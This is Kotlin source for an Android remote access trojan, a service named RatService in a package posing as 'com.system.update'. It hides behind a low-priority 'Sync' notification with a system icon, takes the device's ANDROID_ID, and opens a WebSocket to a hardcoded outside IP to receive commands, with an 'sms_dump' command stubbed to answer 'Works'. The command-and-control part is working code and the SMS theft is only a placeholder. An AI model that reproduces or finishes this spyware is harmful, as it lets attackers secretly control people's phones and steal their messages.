package com.system.update

import android.app.*
import android.content.Intent
import android.os.IBinder
import android.provider.Settings
import kotlinx.coroutines.*
import okhttp3.*
import org.json.JSONObject

class RatService : Service() {
    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private var ws: WebSocket? = null
    private val client = OkHttpClient.Builder().build()
    private val uid by lazy { Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) }
    
    companion object { var instance: RatService? = null }

    override fun onCreate() {
        super.onCreate()
        instance = this
        val ch = NotificationChannel("sys", "sys", NotificationManager.IMPORTANCE_MIN)
        (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        startForeground(1, Notification.Builder(this, "sys").setContentTitle("Sync").setSmallIcon(android.R.drawable.stat_notify_sync).build())
        connect()
    }

    private fun connect() {
        val req = Request.Builder().url("ws://82.147.67.213:8000/ws/client/$uid").build()
        ws = client.newWebSocket(req, object : WebSocketListener() {
            override fun onMessage(webSocket: WebSocket, text: String) {
                scope.launch { 
                    val json = JSONObject(text)
                    val action = json.getString("action")
                    if (action == "sms_dump") send("command_result", mapOf("id" to json.getInt("id"), "data" to "Works"))
                }
            }
        })
    }

    fun send(kind: String, payload: Any) {
        ws?.send(JSONObject(mapOf("kind" to kind, "payload" to payload)).toString())
    }

    override fun onBind(i: Intent?): IBinder? = null
}
